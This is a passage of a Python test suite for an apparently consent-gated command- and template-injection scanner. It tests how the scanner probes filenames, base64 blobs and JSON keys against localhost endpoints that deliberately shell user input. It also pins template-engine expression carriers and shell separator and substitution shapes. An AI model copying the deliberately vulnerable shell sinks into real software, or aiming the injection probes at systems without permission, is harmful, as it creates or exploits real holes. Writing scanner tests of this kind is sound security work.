        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertIn("XML element 'Envelope/Body/getUser/name'", result.stdout)
        self.assertNotIn("EXECUTED (", result.stdout)
        self.assertNotIn("<-- EXECUTED", result.stdout)

    def test_a_signed_envelope_says_why_it_enumerated_nothing(self):
        # Finding nothing in a signed body is a statement about the capture,
        # not about the target, so the run must not let it pass for a clean one.
        signed = ('<Envelope xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
                  "<ds:Signature><ds:SignatureValue>AA==</ds:SignatureValue></ds:Signature>"
                  '<Body><getUser id="42"><name>alice</name></getUser></Body></Envelope>')
        result = self._soap_run("/vuln", body=signed)
        self.assertIn("carries an XML signature", result.stdout)
        self.assertIn("nothing was tested", result.stdout)
        self.assertEqual(result.returncode, 1)

    def test_a_captured_marker_is_never_overwritten_on_the_wire(self):
        # The duplicate-marker regression, measured where it matters: in the
        # bodies the target actually received. A unit test can show the one
        # rendered request; only this shows that no probe in a whole run put
        # the payload in a field nobody selected.
        import json as _json
        import tempfile

        received = []

        def route(method, path, params, headers, body):
            received.append(body or "")
            return 200, "ok"

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("POST /api HTTP/1.1\n"
                               f"Host: {host}\n"
                               "Content-Type: application/json\n"
                               "\n"
                               '{"note": "FUZZ", "cmd": "alice"}')
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "--auto-params", "json", "--methods", "reflected",
                               "--request-scheme", "http", "--environments", "unix",
                               "--contexts", "raw", "--probe-depth", "quick",
                               "--max-payloads", "6")

        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertTrue(received, "the target received nothing")
        # Both fields are enumerated, so `note` carrying the payload is correct
        # in the run that tests `note`. What must never happen is one request
        # carrying it in *both*, which is what the shared marker produced and
        # what makes a confirmation unattributable.
        touched_cmd = 0
        for raw_body in received:
            try:
                parsed = _json.loads(raw_body)
            except ValueError:
                continue
            changed = [field for field, captured in (("note", "FUZZ"), ("cmd", "alice"))
                       if parsed.get(field) != captured]
            self.assertLessEqual(len(changed), 1,
                                 f"the payload landed in {changed}: {raw_body}")
            touched_cmd += "cmd" in changed
        self.assertTrue(touched_cmd, "the run never tested the second point, so this "
                                     "would have passed without exercising the fix")
        # Checked last, so a failure names the behaviour rather than the wording.
        self.assertIn("already contains the literal FUZZ", result.stdout,
                      "the run should say it is using a marker of its own")

    def _upload_run(self, path):
        """Point the whole CLI at an endpoint that shells an upload's filename.

        The realistic shape: a converter, a thumbnailer or an archiver invoked
        with the name the client supplied. `/vuln` runs it; `/reflect` returns
        it. Nothing here reaches the network -- `local_target` binds 127.0.0.1
        on an ephemeral port."""
        import tempfile

        def route(method, path_, params, headers, body_):
            filename = rcekit._multipart_filename(body_ or "") or ""
            # The far side reads the quoted-string form, so it undoes the
            # escaping before the name reaches the command -- which is the half
            # a unit test of the encoder cannot show.
            filename = filename.replace('\\"', '"').replace("\\\\", "\\")
            if path_.startswith("/vuln"):
                pipe = sh_popen("echo converting " + filename + " 2>&1")
                out = pipe.read()
                pipe.close()
            else:  # /reflect: name it back, never run it
                out = "converting " + filename
            return 200, out

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "upload.txt"
            capture.write_text(
                f"POST {path} HTTP/1.1\n"
                f"Host: {host}\n"
                "Content-Type: multipart/form-data; boundary=----B1\n"
                "\n"
                "------B1\n"
                'Content-Disposition: form-data; name="avatar"; filename="a.txt"\n'
                "Content-Type: text/plain\n"
                "\n"
                "file content\n"
                "------B1--\n")
            return self._run("--acknowledge-consent", "-r", str(capture),
                             "--auto-params", "filename", "--methods", "reflected",
                             "--request-scheme", "http", "--environments", "unix",
                             "--contexts", "raw", "--probe-depth", "quick")

    def test_a_filename_sink_is_found_and_confirmed_end_to_end(self):
        result = self._upload_run("/vuln")
        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertIn("multipart filename of 'avatar'", result.stdout)
        self.assertIn("EXECUTED (", result.stdout)
        self.assertIn("at multipart filename of 'avatar'", result.stdout)

    def test_a_filename_endpoint_that_only_echoes_is_never_confirmed(self):
        # The other half of the gate: the same capture, the same probes, a
        # target that names the file back instead of running it.
        result = self._upload_run("/reflect")
        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertIn("multipart filename of 'avatar'", result.stdout)
        self.assertNotIn("EXECUTED (", result.stdout)
        self.assertNotIn("<-- EXECUTED", result.stdout)

    def _blob_run(self, path):
        """Point the whole CLI at an endpoint that shells a field inside a blob.

        The fixture decodes the `state` parameter and shells the `role` field
        out of it, which is the half a unit test of the codec cannot show: the
        payload has to survive percent-encoding, base64 and JSON parsing in
        that order and arrive at the shell intact."""
        import tempfile

        def route(method, path_, params, headers, body_):
            raw = params.get("state", "")
            try:
                pad = "=" * (-len(raw) % 4)
                document = json.loads(base64.b64decode(raw + pad).decode())
            except Exception:
                return 400, "undecodable"
            role = str(document.get("role", ""))
            if path_.startswith("/vuln"):
                pipe = sh_popen("echo " + role + " 2>&1")
                out = pipe.read()
                pipe.close()
            else:  # /reflect: name the field back, never run it
                out = role
            return 200, "role=" + out

        inner = json.dumps({"user": "ali", "role": "guest"})
        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET %s?state=%s HTTP/1.1\nHost: %s\n\n"
                               % (path, _b64(inner), host))
            return self._run("--acknowledge-consent", "-r", str(capture),
                             "--auto-params", "blob", "--methods", "reflected",
                             "--request-scheme", "http", "--environments", "unix",
                             "--contexts", "raw", "--probe-depth", "quick")

    def test_a_field_inside_a_base64_blob_is_confirmed_end_to_end(self):
        result = self._blob_run("/vuln")
        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        # It reached inside the blob rather than probing it as one string...
        self.assertIn("blob in query param 'state', field 'role'", result.stdout)
        # ...and the finding names that point.
        self.assertIn("EXECUTED (", result.stdout)
        self.assertIn("at b64 blob in query param 'state', field 'role'", result.stdout)

    def test_a_blob_endpoint_that_only_echoes_is_never_confirmed(self):
        # The other half of the gate. The same capture, the same probes, a
        # target that names the decoded field back instead of running it.
        result = self._blob_run("/reflect")
        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertIn("blob in query param 'state', field 'role'", result.stdout)
        self.assertNotIn("EXECUTED (", result.stdout)
        self.assertNotIn("<-- EXECUTED", result.stdout)

    def test_enumeration_without_methods_is_refused(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /?a=1 HTTP/1.1\nHost: t.example\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture), "-p", "all")
        self.assertEqual(result.returncode, 1)
        self.assertIn("needs --methods", result.stdout)

    def test_an_unknown_auto_params_kind_is_refused(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /?a=1 HTTP/1.1\nHost: t.example\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "--auto-params", "query,bogus", "--methods", "reflected")
        self.assertEqual(result.returncode, 1)
        self.assertIn("bogus", result.stdout)


class JsonPathTestCase(unittest.TestCase):
    def test_leaf_tokens_take_every_scalar_and_skip_containers(self):
        # Booleans and nulls were excluded here until 3.3.0, and the exclusion
        # was the inherited one: it belongs to the *response* walk, where `true`
        # can carry no computed value, not to the request side, where
        # `{"debug": true}` is a field the application reads. The container half
        # of this assertion is unchanged and still right -- an object or an
        # array carries no value of its own, so replacing one would test the
        # shape rather than a field. See JsonScalarLeafTestCase.
        obj = {"a": {"b": 1}, "ok": True, "none": None, "list": [{"c": "x"}]}
        self.assertEqual(rcekit._json_leaf_tokens(obj),
                         [("a", "b"), ("ok",), ("none",), ("list", 0, "c")])
        self.assertEqual(rcekit._json_leaf_tokens({"o": {}, "a": [], "s": "x"}),
                         [("s",)])

    def test_rendering_is_readable_and_quotes_ambiguous_keys(self):
        self.assertEqual(rcekit._render_json_path(("user", "profile", "name")),
                         "user.profile.name")
        self.assertEqual(rcekit._render_json_path(("items", 0, "v")), "items[0].v")
        # A key containing the separator must not render as the nested path of
        # the same spelling.
        self.assertEqual(rcekit._render_json_path(("user.name",)), '["user.name"]')
        self.assertNotEqual(rcekit._render_json_path(("user.name",)),
                            rcekit._render_json_path(("user", "name")))

    def test_setting_a_missing_path_fails_rather_than_creating_it(self):
        obj = {"a": {"b": 1}}
        self.assertFalse(rcekit._set_json_tokens(obj, ("a", "zzz", "q"), "X"))
        self.assertFalse(rcekit._set_json_tokens(obj, ("list", 3), "X"))
        self.assertFalse(rcekit._set_json_tokens(obj, (), "X"))
        self.assertTrue(rcekit._set_json_tokens(obj, ("a", "b"), "X"))
        self.assertEqual(obj["a"]["b"], "X")

    def test_a_deeply_nested_body_is_bounded_not_fatal(self):
        deep = json.loads("[" * 400 + '"x"' + "]" * 400)
        self.assertEqual(rcekit._json_leaf_tokens(deep, max_depth=8), [])


class JsonKeyBoundaryTestCase(unittest.TestCase):
    """A JSON key may itself contain the characters a dotted path uses.

    Addressing by a joined string could not tell `{"user.name": ...}` from
    `{"user": {"name": ...}}`: both rendered as `user.name`, so the literal key
    was never probed and both candidates mutated the nested field — a false
    negative and a misattributed finding at once."""

    RAW = ('POST /a HTTP/1.1\r\nHost: t.example\r\nContent-Type: application/json\r\n\r\n'
           '{"user.name": "sinkA", "user": {"name": "sinkB"}, "a[0]": "sinkC"}')

    def setUp(self):
        self.req = parse_raw_request(self.RAW)
        self.points = [p for p in rcekit.enumerate_injection_points(self.req)
                       if p.kind == "json"]

    def _place(self, point):
        placed = rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, "FUZZ")
        return json.loads(placed[2]) if placed else None

    def test_ambiguous_keys_get_distinct_labels(self):
        names = [p.name for p in self.points]
        self.assertEqual(len(names), len(set(names)), names)
        self.assertIn('["user.name"]', names)
        self.assertIn("user.name", names)
        self.assertIn('["a[0]"]', names)

    def test_each_candidate_reaches_its_own_leaf(self):
        placed = {p.name: self._place(p) for p in self.points}
        self.assertEqual(placed['["user.name"]']["user.name"], "FUZZ")
        self.assertEqual(placed['["user.name"]']["user"]["name"], "sinkB",
                         "the nested field must be untouched")
        self.assertEqual(placed["user.name"]["user"]["name"], "FUZZ")
        self.assertEqual(placed["user.name"]["user.name"], "sinkA",
                         "the literal key must be untouched")
        self.assertEqual(placed['["a[0]"]']["a[0]"], "FUZZ")

    def test_no_candidate_is_silently_skipped(self):
        for point in self.points:
            self.assertIsNotNone(self._place(point), point.name)

    def test_a_deeply_nested_capture_does_not_kill_enumeration(self):
        # json.loads recurses in C, so a deep body would end `-p all` with a
        # traceback rather than an enumeration.
        deep = "[" * 3000 + '"x"' + "]" * 3000
        raw = ('POST /a?q=1 HTTP/1.1\r\nHost: t.example\r\n'
               'Content-Type: application/json\r\n\r\n' + deep)
        points = rcekit.enumerate_injection_points(parse_raw_request(raw))
        self.assertFalse([p for p in points if p.kind == "json"],
                         "an unparseable body yields no JSON candidates")
        self.assertTrue([p for p in points if p.kind == "query"],
                        "and the rest of the request still enumerates")


class DetectionCostEstimateTestCase(unittest.TestCase):
    """The ladder, the carriers and the candidate count each multiply request
    volume, so the number is printed before the traffic rather than inferred
    from it afterwards."""

    def setUp(self):
        self.gen = RCEKit()
        self.records = [make_record(environment="unix", context="raw")]

    def test_the_estimate_matches_what_a_run_actually_sends(self):
        estimate = self.gen.estimate_detection_probes(self.records, ["reflected"])
        with local_target(lambda *a: (200, "static")) as base:
            results = self.gen.run_detection(
                self.records, url=f"{base}/?x=FUZZ", methods=["reflected"])
        self.assertEqual(estimate, len(results))

    def test_the_estimate_sends_nothing(self):
        # It must be safe to call before the consent-gated traffic starts.
        estimate = self.gen.estimate_detection_probes(
            self.records, ["reflected", "eval"], {"sink_shapes": ("sep",)})
        self.assertGreater(estimate, 0)

    def test_narrowing_the_ladder_lowers_the_estimate(self):
        wide = self.gen.estimate_detection_probes(self.records, ["reflected"])
        narrow = self.gen.estimate_detection_probes(
            self.records, ["reflected"], {"sink_shapes": ("sep",)})
        self.assertLess(narrow, wide)

    def test_an_unknown_method_is_ignored_rather_than_fatal(self):
        self.assertEqual(self.gen.estimate_detection_probes(self.records, ["nosuchmethod"]), 0)

    def test_the_estimate_honours_max_payloads(self):
        # An estimate that ignores the cap is wrong exactly when the operator
        # reached for the budget guard.
        uncapped = self.gen.estimate_detection_probes(self.records, ["reflected"])
        self.assertGreater(uncapped, 12)
        self.assertEqual(
            self.gen.estimate_detection_probes(self.records, ["reflected"], max_payloads=12), 12)

    def test_the_capped_estimate_still_matches_a_capped_run(self):
        with local_target(lambda *a: (200, "static")) as base:
            results = self.gen.run_detection(
                self.records, url=f"{base}/?x=FUZZ", methods=["reflected"], max_payloads=12)
        self.assertEqual(
            self.gen.estimate_detection_probes(self.records, ["reflected"], max_payloads=12),
            len(results))


class EvalCarrierTestCase(unittest.TestCase):
    """Engine carriers for the `eval` probe.

    A carrier exists for exactly one reason: the engine is vulnerable and the
    bare probe cannot see it, so a target that really does evaluate the
    template reads as `negative`. Five engines were measured to be in that
    position, two ways. Freemarker, Velocity and Thymeleaf evaluate the
    expression and do not put the bare product in the response; Liquid and
    Django have no arithmetic operator at all and multiply through a filter and
    a tag instead. Every other engine tested — including OGNL with member
    access denied outright, SpEL's restricted context, and Jinja2's
    SandboxedEnvironment — returns the bare product from the bare probe, so a
    sandbox is not what carriers are for."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="java", context="raw")

    def _probes(self, config=None):
        import random as _random
        return EvalExpr(self.gen, config or {}).build_probes(self.rec, _random.Random(42))

    def test_the_corpus_declares_the_carriers(self):
        # Invariant: new payload material is declarative, so coverage can be
        # extended without touching Python.
        self.assertTrue(self.gen.eval_carriers)
        for name, carrier in self.gen.eval_carriers.items():
            self.assertIn("template", carrier, name)
            # The joined expression, or *both* operands. An engine that
            # multiplies through a filter or a tag needs them apart and cannot
            # use the joined one; one operand on its own is no better than none,
            # because the target is never handed the other and nothing it can
            # compute is the product RCEKit is looking for.
            left, right = EvalExpr.CARRIER_OPERAND_TOKENS
            template = carrier["template"]
            self.assertTrue(
                EvalExpr.CARRIER_TOKEN in template
                or (left in template and right in template),
                f"{name} is not parameterised by both operands, so it cannot confirm")
            self.assertTrue(carrier.get("notes"), f"{name} must say why it exists")
            self.assertTrue(carrier.get("verified"),
                            f"{name} must record what it was measured against")

    def test_bare_forms_come_first(self):
        # Fewest requests and the cleanest evidence line, and they already cover
        # every engine that returns a bare product.
        probes = self._probes()
        carriers = [i for i, p in enumerate(probes) if p.carrier]
        bare = [i for i, p in enumerate(probes) if not p.carrier]
        self.assertTrue(bare and carriers)
        self.assertLess(max(bare), min(carriers))

    def test_carriers_do_not_change_the_oracle(self):
        # The carrier varies the wrapper, never the proof: the expected value is
        # still a product of random operands that the payload never spells out.
        for probe in self._probes():
            self.assertNotIn(probe.expected, probe.payload)
        # And every payload is parameterised by *this run's* operands. Asserting
        # `forbidden in payload` used to stand in for that, but a filter carrier
        # writes `{{ a | times: b }}` and never spells the joined `a*b` out at
        # all -- and setting `forbidden` to the rendered body to make it fit
        # would have made the assertion equal `payload in payload`, true for
        # every carrier however broken.
        expr = next(p.forbidden for p in self._probes() if not p.carrier)
        left, right = expr.split("*")
        for probe in self._probes():
            self.assertIn(left, probe.payload, probe.carrier or "bare")
            self.assertIn(right, probe.payload, probe.carrier or "bare")

    def test_every_probe_shares_one_expected_value(self):
        self.assertEqual(len({p.expected for p in self._probes()}), 1)

    def test_the_shipped_carriers_render_exactly_what_was_verified(self):
        # Pinned deliberately. Each of these strings was run through the real
        # engine and confirmed to yield the bare product where the bare ${a*b}
        # does not; changing one silently would undo that without any test
        # noticing.
        rendered = {p.carrier: p.payload for p in self._probes() if p.carrier}
        # Taken from a *bare* probe: a carrier's `forbidden` is the joined
        # arithmetic, but reading it from a carrier made this test compare the
        # freemarker payload against itself once the carriers stopped all
        # containing it.
        expr = next(p.forbidden for p in self._probes() if not p.carrier)
        a, b = expr.split("*")
        self.assertEqual(rendered["freemarker"], f"${{({expr})?c}}")
        self.assertEqual(rendered["velocity"], f"#set($rk={expr})$rk")
        self.assertEqual(rendered["thymeleaf"], f"[[${{{expr}}}]]")
        self.assertEqual(rendered["liquid"], f"{{{{ {a} | times: {b} }}}}")
        self.assertEqual(rendered["django"], f"{{% widthratio {a} 1 {b} %}}")

    def test_eval_engines_narrows_the_carriers(self):
        probes = self._probes({"eval_engines": ("velocity",)})
        self.assertEqual({p.carrier for p in probes if p.carrier}, {"velocity"})
        self.assertTrue([p for p in probes if not p.carrier], "bare forms always stay")

    def test_an_unknown_engine_name_selects_no_carrier_but_keeps_the_bare_probes(self):
        probes = self._probes({"eval_engines": ("nosuchengine",)})
        self.assertEqual([p for p in probes if p.carrier], [])
        self.assertEqual(len(probes), len(EvalExpr._FORMS))

    def test_the_evidence_names_the_carrier(self):
        # So a finding says which engine quirk it had to work around, rather
        # than leaving the tester to rediscover it.
        probe = next(p for p in self._probes() if p.carrier == "freemarker")
        verdict = EvalExpr(self.gen).confirm(
            Observation(200, f"out {probe.expected} end", control_body="idle"), probe)
        self.assertEqual(verdict.status, "executed")
        self.assertIn("freemarker carrier", verdict.evidence)

    def test_a_bare_confirmation_evidence_is_unchanged(self):
        probe = next(p for p in self._probes() if not p.carrier)
        verdict = EvalExpr(self.gen).confirm(
            Observation(200, f"out {probe.expected} end", control_body="idle"), probe)
        self.assertEqual(verdict.status, "executed")
        self.assertNotIn("carrier", verdict.evidence)

    def test_a_digit_grouping_engine_confirms_only_through_its_carrier(self):
        # Freemarker's actual behaviour, without needing Freemarker: it renders
        # a bare ${a*b} with the locale's grouping separators, so the product
        # RCEKit searches for is absent from a target that evaluated it
        # perfectly. Measured: '${a*b}' -> '2,070,761,401'.
        def route(method, path, params, headers, body):
            value = params.get("t", "")
            if value.startswith("${(") and value.endswith(")?c}"):
                return 200, str(eval(value[3:-4]))          # ?c: bare digits
            if value.startswith("${") and value.endswith("}"):
                return 200, "{:,}".format(eval(value[2:-1]))  # grouped digits
            return 200, value

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?t=FUZZ", methods=["eval"])
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "the carrier must reach a digit-grouping engine")
        self.assertTrue(all("freemarker carrier" in r["detail"] for r in confirmed))

    def test_a_clean_target_stays_negative_with_carriers_enabled(self):
        with local_target(lambda *a: (200, "<html>static 3979016000</html>")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?t=FUZZ", methods=["eval"])
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class SinkShapeLadderTestCase(unittest.TestCase):
    """The sink-shape ladder: the shapes an injected value can land in.

    The rung that carries the weight is `subshell`. Its value is *not* where it
    first looks: `reflected`'s arithmetic core `$((a+b))` is expanded by the
    shell inside double quotes anyway, so that method already confirmed on a
    quoted sink without any new rung. The methods whose core has to actually
    *run* something — file (a redirect), time (a sleep), oob (a fetch) — are
    completely inert inside those quotes, and a command substitution is the only
    shape that reaches them there. These lock that distinction in, because it is
    the reason the rung exists."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _payloads(self, context, config=None, method=ReflectedMath):
        import random as _random
        rec = make_record(environment="unix", context=context)
        return [p.payload for p in method(self.gen, config or {}).build_probes(
            rec, _random.Random(5))]

    # -- shape parsing -------------------------------------------------------

    def test_auto_and_empty_mean_the_whole_ladder(self):
        for value in (None, "", "auto"):
            self.assertIsNone(rcekit.parse_sink_shapes(value), value)

    def test_named_rungs_are_parsed_in_order(self):
        self.assertEqual(rcekit.parse_sink_shapes("sq,subshell"), ("sq", "subshell"))
        self.assertEqual(rcekit.parse_sink_shapes(" raw , sep "), ("raw", "sep"))

    def test_an_unknown_rung_is_refused_by_name(self):
        # Silently narrowing a run to nothing because of a typo would report a
        # clean negative from a run that tested almost nothing.
        with self.assertRaises(ValueError) as ctx:
            rcekit.parse_sink_shapes("sq,bogus")
        self.assertIn("bogus", str(ctx.exception))

    def test_every_rung_has_a_plan_line(self):
        lines = rcekit.sink_shape_plan(None)
        self.assertEqual(len(lines), len(rcekit.SINK_SHAPE_RUNGS))
        for rung in rcekit.SINK_SHAPE_RUNGS:
            self.assertTrue(any(f" {rung} " in line for line in lines), rung)

    def test_the_plan_lists_only_the_selected_rungs(self):
        lines = rcekit.sink_shape_plan(("sq", "subshell"))
        self.assertEqual(len(lines), 2)
        self.assertTrue(any(" sq " in line for line in lines))
        self.assertFalse(any(" chain " in line for line in lines))

    def test_an_empty_selection_is_not_an_absent_one(self):
        """The near neighbour the plan was getting wrong, and the whole bug.

        `None` means no selection was made, so the whole ladder is tried. An
        empty tuple means every rung was narrowed away, so nothing is. They are
        opposite facts, and `shapes or SINK_SHAPE_RUNGS` read them as the same
        one because an empty tuple is falsy -- so the run that sends no shell
        probe at all printed the plan of a full sweep."""
        self.assertEqual(len(rcekit.sink_shape_plan(None)),
                         len(rcekit.SINK_SHAPE_RUNGS))
        self.assertEqual(rcekit.sink_shape_plan(()), [])
        # And the narrowing that produces it, so the two halves stay joined:
        # cmd.exe has no quote-breakout rung, so asking for one leaves nothing.
        empty = rcekit.effective_sink_shapes({"sink_shapes": ("sq",),
                                              "sink_env": "windows"})
        self.assertEqual(empty, ())
        self.assertEqual(rcekit.sink_shape_plan(empty), [])
        # The near neighbour on the other side: a narrowing that leaves one
        # rung still prints that one, so the fix did not silence the plan.
        kept = rcekit.effective_sink_shapes({"sink_shapes": ("sq",),
                                             "sink_env": "unix"})
        self.assertEqual(kept, ("sq",))
        self.assertEqual(len(rcekit.sink_shape_plan(kept)), 1)

    # -- substitution contexts ----------------------------------------------

    def test_substitution_contexts_get_no_separator(self):
        # $(...) does not break out of a running command, it is an expression
        # evaluated where it sits. A leading ';' would be a syntax error inside
        # the substitution.
        for context, opener in (("shell_subshell", "$("), ("shell_backtick", "`")):
            for payload in self._payloads(context):
                self.assertTrue(payload.startswith(opener), payload)
                self.assertFalse(payload.startswith(("; ", "| ", "&& ")), payload)

    def test_substitution_probes_still_carry_an_unforgeable_expected_value(self):
        import random as _random
        rec = make_record(environment="unix", context="shell_subshell")
        for probe in ReflectedMath(self.gen).build_probes(rec, _random.Random(5)):
            self.assertNotIn(probe.expected, probe.payload)

    def test_the_backtick_context_drops_shapes_that_carry_a_backtick(self):
        # Backticks do not nest: a body carrying its own would close the outer
        # substitution early, so the probe could only ever come back negative.
        for payload in self._payloads("shell_backtick"):
            self.assertEqual(payload.count("`"), 2, payload)

    def test_the_subshell_context_keeps_them_because_it_nests(self):
        # $( ) does nest, so it carries every shape including the backtick one —
        # dropping it there would be a lost probe for no reason.
        self.assertTrue(any("`expr " in p for p in self._payloads("shell_subshell")))

    def test_substitution_carriers_are_added_under_auto(self):
        carriers = self.gen._quoted_shell_carriers([self.rec], {("unix", "raw")}, {})
        contexts = {c.context for c in carriers}
        self.assertIn("shell_subshell", contexts)
        self.assertIn("shell_backtick", contexts)
        self.assertIn("shell_single_quoted", contexts)

    def test_naming_rungs_narrows_which_carriers_are_added(self):
        carriers = self.gen._quoted_shell_carriers(
            [self.rec], {("unix", "raw")}, {"sink_shapes": ("sq",)})
        self.assertEqual({c.context for c in carriers}, {"shell_single_quoted"})

    def test_explicit_contexts_still_suppress_the_extra_carriers(self):
        self.assertEqual(
            self.gen._quoted_shell_carriers([self.rec], {("unix", "raw")},
                                            {"contexts_explicit": True}), [])

    # -- the raw rung --------------------------------------------------------

    def test_the_ladder_sends_the_bare_command_alongside_the_separators(self):
        # A qx/$input/ sink used to need --sink-raw, so it reported clean unless
        # the operator already suspected its shape. The ladder tries it.
        payloads = self._payloads("raw")
        self.assertTrue(any(p.startswith("; ") for p in payloads))
        self.assertTrue(any(p.startswith("echo ") for p in payloads),
                        "the raw rung must send a bare command too")

    def test_sink_raw_still_narrows_to_the_bare_command_only(self):
        payloads = self._payloads("raw", {"sink_raw": True})
        self.assertTrue(payloads)
        for payload in payloads:
            self.assertFalse(payload.lstrip().startswith((";", "|", "&")), payload)

    def test_dropping_the_raw_rung_drops_the_bare_command(self):
        # Every payload stays separator-led. The space-free shape trims the
        # separator's trailing space (a space-stripping sink would remove it
        # anyway), so the check is on the separator character, not the spelling.
        payloads = self._payloads("raw", {"sink_shapes": ("sep", "chain")})
        self.assertTrue(payloads)
        for payload in payloads:
            self.assertTrue(payload.startswith((";", "|", "&")), payload)

    def test_every_shell_method_gets_the_raw_rung(self):
        # The rung used to live only in _wrap_variants, so it reached
        # `reflected` and nothing else: file/time/oob read the separator list
        # directly and never sent a bare command to a whole-command sink.
        import random as _random
        config = {"webroot": "/var/www", "web_base_url": "http://t",
                  "time_base": 2, "oob_host": "x.example"}
        for name, cls in (("reflected", ReflectedMath), ("file", FileBased),
                          ("oob", rcekit.OobCallback)):
            probes = cls(self.gen, config).build_probes(self.rec, _random.Random(1))
            self.assertTrue(any(p.payload.startswith(("echo ", "sleep ", "curl ", "awk ",
                                                      "expr ", "wget ", "nslookup ", "host "))
                                for p in probes),
                            f"{name} sends no bare command under the full ladder")

    def test_the_timing_method_reaches_the_raw_rung_in_its_second_wave(self):
        # time screens in two waves to avoid paying a sleep per separator up
        # front, so the raw candidate lands in the second wave rather than the
        # first. It must still be reached.
        import random as _random
        method = ParametricTime(self.gen, {"time_base": 2})
        first = method.build_probes(self.rec, _random.Random(1))
        series = [(p, Observation(status=200, body="", elapsed=0.1)) for p in first]
        second = method.next_probes(series)
        self.assertIn(None, {p.separator for p in second})
        self.assertTrue(any(p.payload.startswith("sleep ") for p in second))

    def test_narrowing_to_raw_leaves_every_method_with_probes(self):
        # Narrowing to `raw` used to empty the separator list, so file/time/oob
        # built ZERO probes -- and an aggregate method judging zero samples
        # answered `negative`. A run that tested nothing must never read as
        # "not vulnerable".
        import random as _random
        config = {"webroot": "/var/www", "web_base_url": "http://t", "time_base": 2,
                  "oob_host": "x.example", "sink_shapes": ("raw",)}
        for name, cls in (("reflected", ReflectedMath), ("file", FileBased),
                          ("time", ParametricTime), ("oob", rcekit.OobCallback)):
            probes = cls(self.gen, config).build_probes(self.rec, _random.Random(1))
            self.assertTrue(probes, f"{name} built no probes for --sink-shape raw")

    def test_a_method_that_built_no_probes_reports_nothing_rather_than_negative(self):
        # The engine-level guard behind that. An aggregate method's honest
        # answer to an empty series ("no delay was observed") is `negative`, so
        # the row must not be emitted at all -- which is what lets the engine's
        # own nothing-tested path fire instead.
        # An explicit --contexts suppresses the sq carrier, and naming only the
        # sq rung leaves the raw carrier with no separators and no raw rung —
        # so nothing anywhere builds a probe.
        with local_target(lambda *a: (200, "ok")) as base:
            results = self.gen.run_detection(
                [make_record(environment="unix", context="raw")],
                url=f"{base}/?host=FUZZ", methods=["time"],
                config={"time_base": 1, "sink_shapes": ("sq",), "contexts_explicit": True})
        self.assertEqual(results, [],
                         "a carrier with no probes must not produce a verdict")
        self.assertEqual(rcekit.overall_detection_verdict(results), "nothing-tested")

    # -- the effective ladder ------------------------------------------------

    def test_effective_shapes_drop_raw_when_separators_are_pinned(self):
        self.assertNotIn("raw", rcekit.effective_sink_shapes({"separators": ["| "]}))
        self.assertIn("raw", rcekit.effective_sink_shapes({}))

    def test_effective_shapes_drop_context_rungs_when_contexts_are_explicit(self):
        # An explicit --contexts suppresses the added carriers, so those rungs
        # never get anything to ride on.
        effective = rcekit.effective_sink_shapes({"contexts_explicit": True})
        for rung in ("sq", "dq", "subshell"):
            self.assertNotIn(rung, effective)
        self.assertIn("sep", effective)

    def test_sink_raw_reduces_the_effective_ladder_to_raw(self):
        self.assertEqual(rcekit.effective_sink_shapes({"sink_raw": True}), ("raw",))

    def test_an_explicit_shape_choice_survives_the_other_narrowings(self):
        self.assertEqual(
            rcekit.effective_sink_shapes({"separators": ["| "], "sink_shapes": ("sep", "raw")}),
            ("sep", "raw"))

    def test_the_printed_plan_matches_what_the_engine_will_do(self):
        # The plan is presented as an audit of the traffic about to be sent, so
        # printing the raw flag would describe a run that is not the one about
        # to happen.
        config = {"separators": ["| "]}
        self.assertEqual(ReflectedMath(self.gen, config)._raw_rung_selected(),
                         "raw" in rcekit.effective_sink_shapes(config))
        lines = rcekit.sink_shape_plan(rcekit.effective_sink_shapes(config))
        self.assertFalse(any(" raw " in line for line in lines), lines)

    # -- separator rungs -----------------------------------------------------

    def test_naming_separators_suppresses_the_raw_rung(self):
        # Naming the separators is a statement that the sink is separator-led,
        # so a bare command is not one of the shapes the operator asked for.
        payloads = self._payloads("raw", {"separators": ["| "]})
        self.assertTrue(payloads)
        for payload in payloads:
            self.assertTrue(payload.startswith("|"), payload)

    def test_naming_the_raw_rung_overrides_that(self):
        # --sink-shape is the more specific say, so it wins over the inference.
        payloads = self._payloads("raw", {"separators": ["| "],
                                          "sink_shapes": ("sep", "raw")})
        self.assertTrue(any(p.startswith("echo ") for p in payloads), payloads)

    def test_separator_rungs_select_their_own_separators(self):
        method = ReflectedMath(self.gen, {"sink_shapes": ("chain",)})
        self.assertEqual(method._separators("unix"), ("| ", "|| ", "&& "))
        method = ReflectedMath(self.gen, {"sink_shapes": ("sep", "newline")})
        self.assertEqual(method._separators("unix"), ("; ", "\n"))

    def test_selecting_no_separator_rung_empties_the_sweep(self):
        # With only sq/subshell selected, a separator-led probe is a request
        # that cannot confirm.
        method = ReflectedMath(self.gen, {"sink_shapes": ("sq", "subshell")})
        self.assertEqual(method._separators("unix"), ())
